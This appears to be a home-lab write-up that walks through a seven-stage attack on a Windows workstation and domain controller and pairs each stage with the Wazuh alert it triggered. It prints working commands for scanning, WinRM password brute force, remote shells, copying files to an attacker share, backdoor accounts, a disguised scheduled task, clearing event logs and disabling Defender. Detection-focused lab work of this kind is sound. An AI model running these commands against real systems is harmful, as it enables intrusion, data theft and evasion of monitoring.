# Attack Chain — Detailed Walkthrough

This document walks through each stage of the attack performed in the lab environment.

---

## Environment

- **Attacker:** Kali Linux
- **Target Network:** `10.0.0.0/24`
- **Primary Target:** Windows 11 workstation (`10.0.0.100`)
- **Final Target:** Windows Server 2025 DC (`10.0.0.5`)

---

## Stage 1 — Reconnaissance

**Tool:** `nmap`  
**Goal:** Discover live hosts, open ports, and services running on the network

```bash
# Host discovery
nmap -sn 10.0.0.0/24

# Full service and OS scan on discovered hosts
nmap -sV -sC -O 10.0.0.100
nmap -sV -sC -O 10.0.0.5
```

**What we found:**
- `10.0.0.100` — Windows 11 workstation with RDP (3389) and WinRM (5985) open
- `10.0.0.5` — Windows Server 2025 DC with LDAP (389), Kerberos (88), DNS (53), RDP open
- `10.0.0.101` — Ubuntu client with SSH (22) open

**Wazuh Detection:** Multiple failed connection attempts and port scan signatures logged by the agents.

---

## Stage 2 — Initial Access

**Tools:** `Hydra`, `Evil-WinRM`, `xfreerdp`  
**Goal:** Gain access to the Windows 11 workstation using brute-forced credentials

```bash
# Brute force WinRM credentials
hydra -l administrator -P /usr/share/wordlists/rockyou.txt winrm://10.0.0.100

# Gain shell access via Evil-WinRM
evil-winrm -i 10.0.0.100 -u administrator -p <cracked_password>

# Alternative: RDP access
xfreerdp /u:administrator /p:<cracked_password> /v:10.0.0.100
```

**Wazuh Detection:** Multiple failed login attempts (Event ID 4625) followed by a successful login (Event ID 4624) from an external IP triggered brute-force detection rules.

---

## Stage 3 — Lateral Movement

**Goal:** Move from the compromised workstation to a second machine on the network

```bash
# From inside Evil-WinRM session on win-client
# Enumerate other hosts and shares
net view /domain
net user /domain

# Move to DC using harvested credentials
evil-winrm -i 10.0.0.5 -u administrator -p <password>
```

**Wazuh Detection:** Logon events showing a new session originating from a workstation IP (not expected behavior for admin logins) triggered lateral movement alerts.

---

## Stage 4 — Privilege Escalation

**Goal:** Escalate to Domain Admin on the Domain Controller

```bash
# Enumerate domain privileges
whoami /priv
net localgroup administrators

# Exploit misconfigured AD permissions or use harvested DA credentials
# to gain full Domain Admin access
```

**Wazuh Detection:** Sensitive privilege use events (Event ID 4672) and group membership changes logged.

---

## Stage 5 — Data Exfiltration

**Goal:** Access and copy sensitive data from the Domain Controller

```bash
# On the DC — locate and copy sensitive files
dir C:\Users\Administrator\Documents
copy C:\Users\Administrator\Documents\sensitive.txt \\attacker-share\loot\

# Or compress and transfer
Compress-Archive -Path C:\SensitiveData -DestinationPath C:\temp\data.zip
```

**Wazuh Detection:** File access events and unusual outbound connections flagged by File Integrity Monitoring (FIM).

---

## Stage 6 — Persistence

**Goal:** Maintain access even after a reboot or password change

```bash
# Create a backdoor local admin account
net user backdoor P@ssw0rd123 /add
net localgroup administrators backdoor /add

# Create a scheduled task for persistence
schtasks /create /tn "WindowsUpdate" /tr "cmd.exe /c whoami" /sc onlogon /ru system
```

**Wazuh Detection:** New user account creation (Event ID 4720) and scheduled task creation (Event ID 4698) triggered persistence detection rules.

---

## Stage 7 — Defense Evasion

**Goal:** Cover tracks by clearing logs and disabling security tools

```bash
# Clear Windows Event Logs
wevtutil cl System
wevtutil cl Security
wevtutil cl Application

# Disable Windows Defender
Set-MpPreference -DisableRealtimeMonitoring $true
```

**Wazuh Detection:** Wazuh itself detected the log clearing attempt via its own integrity checks and generated a high-severity alert even as logs were being wiped.

---

## Summary

| Stage | Tool Used | Wazuh Alert Triggered |
|---|---|---|
| Reconnaissance | Nmap | Port scan detection |
| Initial Access | Hydra + Evil-WinRM | Brute force + successful login alert |
| Lateral Movement | Evil-WinRM | Unusual logon source alert |
| Privilege Escalation | Manual AD enumeration | Sensitive privilege use alert |
| Data Exfiltration | PowerShell / copy | FIM + outbound connection alert |
| Persistence | net user + schtasks | New account + scheduled task alert |
| Defense Evasion | wevtutil | Log clearing detected |
